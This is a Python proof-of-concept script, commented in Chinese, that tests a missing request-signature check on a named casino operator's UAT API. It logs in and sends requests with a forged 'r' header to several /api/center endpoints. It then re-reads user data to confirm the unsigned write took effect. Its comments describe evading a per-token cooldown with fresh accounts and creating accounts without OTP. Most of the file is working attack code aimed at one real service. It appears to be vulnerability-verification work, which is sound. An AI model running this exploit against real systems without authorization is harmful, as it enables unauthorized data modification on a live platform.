#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
pocketcoins / casino-api  /api/center 端点级 r 签名缺失 —— 四步判定脚本

结论：updateUserGuideTimes / casinoProperty / vip / banner / getUserPriorityPlatformSwitch
     只判断 r 头是否存在，不校验内容；settingSwitch / getUserInfo / updatePassword 会正确 403。

用法：
  python3 center_r_bypass.py --base https://uat-casino-api.pocketcoins.co \
      --account <MSISDN> --password '<REDACTED>'

注意：
  * 必须 --noproxy 直连（脚本内 trust_env/ProxyHandler 已置空），否则代理页污染判据。
  * 同一 token 对同一端点连续 3 次左右会被冷却成统一 403 → 用全新账号、先发坏 r 单发判定。
"""
import argparse
import hashlib
import json
import time
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def md5(s: str) -> str:
    return hashlib.md5(s.encode("utf-8")).hexdigest()


def sign(token: str, secret: str, tm: int, urlstr: str, body: str) -> str:
    # r = md5(token + secretKey + time + urlStr + md5(body))
    return md5(f"{token}{secret}{tm}{urlstr}{md5(body)}")


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        # 关键：绕过系统代理
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))

    def call(self, path, token=None, secret=None, method="POST", body="{}",
             r_override=None, tm=None):
        tm = tm or int(time.time() * 1000)
        urlstr = ""
        if method == "GET" and "?" in path:
            qs = urllib.parse.parse_qsl(path.split("?", 1)[1], keep_blank_values=True)
            urlstr = "&".join(f"{k}={v}" for k, v in sorted(qs, key=lambda x: x[0]))
        body_md5_src = body if method == "POST" else ""
        r = r_override if r_override is not None else sign(token, secret, tm, urlstr, body_md5_src)

        req = urllib.request.Request(self.base + path, method=method)
        req.add_header("User-Agent", UA)
        req.add_header("Content-Type", "application/json")
        if token:
            req.add_header("token", token)
            req.add_header("time", str(tm))
            req.add_header("r", r)
        data = None
        if method == "POST":
            data = body.encode("utf-8")
        try:
            resp = self.opener.open(req, data=data, timeout=25)
            raw = resp.read().decode("utf-8", "replace")
            return resp.status, raw
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")


def jload(raw):
    try:
        return json.loads(raw)
    except Exception:
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--account", required=True, help="国际格式手机号，如 254XXXXXXXXX")
    ap.add_argument("--password", required=True, help="明文口令（脚本内自行 md5）")
    ap.add_argument("--platform", default=3)
    ap.add_argument("--channel", default="KSWVVSYS")
    ap.add_argument("--country", default="ke")
    a = ap.parse_args()

    c = Client(a.base)

    # ---------- 0) 登录取 token / secretKey ----------
    login_body = json.dumps({
        "account": a.account,
        "password": md5(a.password),
        "device": {"udid": "poc-" + md5(a.account)[:16]},
        "platform": a.platform,
        "channel": a.channel,
    }, separators=(",", ":"))
    st, raw = c.call("/api/center/login", method="POST", body=login_body)
    j = jload(raw) or {}
    data = j.get("data") or {}
    token, secret = data.get("token"), data.get("secretKey")
    print(f"[0] login -> {st} result={j.get('result')} userId={data.get('userId')}")
    if not token or not secret:
        print("    [!] 没拿到 token/secretKey（uat 可用 /api/center/nootp/register 免 OTP 建号）")
        return

    # ---------- 1) 正确签名读基线 ----------
    st, raw = c.call("/api/center/user/getUserInfo", token, secret, "POST", "{}")
    j = jload(raw) or {}
    before = (j.get("data") or {}).get("guideTimes")
    print(f"[1] baseline getUserInfo -> {st} result={j.get('result')} guideTimes={before}")

    # ---------- 2) 坏 r 写 ----------
    st, raw = c.call("/api/center/user/updateUserGuideTimes", token, secret,
                     "POST", "{}", r_override="x")
    print(f"[2] updateUserGuideTimes r=x -> {st} {raw[:160]}")

    # ---------- 3) 正确签名回读，验证真落库 ----------
    st, raw = c.call("/api/center/user/getUserInfo", token, secret, "POST", "{}")
    j = jload(raw) or {}
    after = (j.get("data") or {}).get("guideTimes")
    print(f"[3] re-read -> {st} guideTimes={after}  (写前 {before}，变化={before != after})")

    # ---------- 4) 阴性对照（应 403）+ 只读端点漏验签 ----------
    st, raw = c.call(f"/api/center/user/settingSwitch?country={a.country}", token, secret,
                     "GET", r_override="x")
    print(f"[4a] settingSwitch r=x (阴性对照，期望 403) -> {st} {raw[:120]}")

    for p in (f"/api/center/user/casinoProperty?country={a.country}",
              "/api/center/user/vip",
              f"/api/center/user/banner?country={a.country}",
              f"/api/center/user/getUserPriorityPlatformSwitch?country={a.country}"):
        st, raw = c.call(p, token, secret, "GET", r_override="x")
        j = jload(raw) or {}
        print(f"[4b] {p} r=x -> {st} result={j.get('result')} info={j.get('info')}")

    print("\n判定：2) result=1 且 3) guideTimes 变化 => 写端点漏验签成立；"
          "4a) 必须 403（否则是全站不验签，结论降级）；4b) result=1 => 只读端点同样漏验签。")


if __name__ == "__main__":
    main()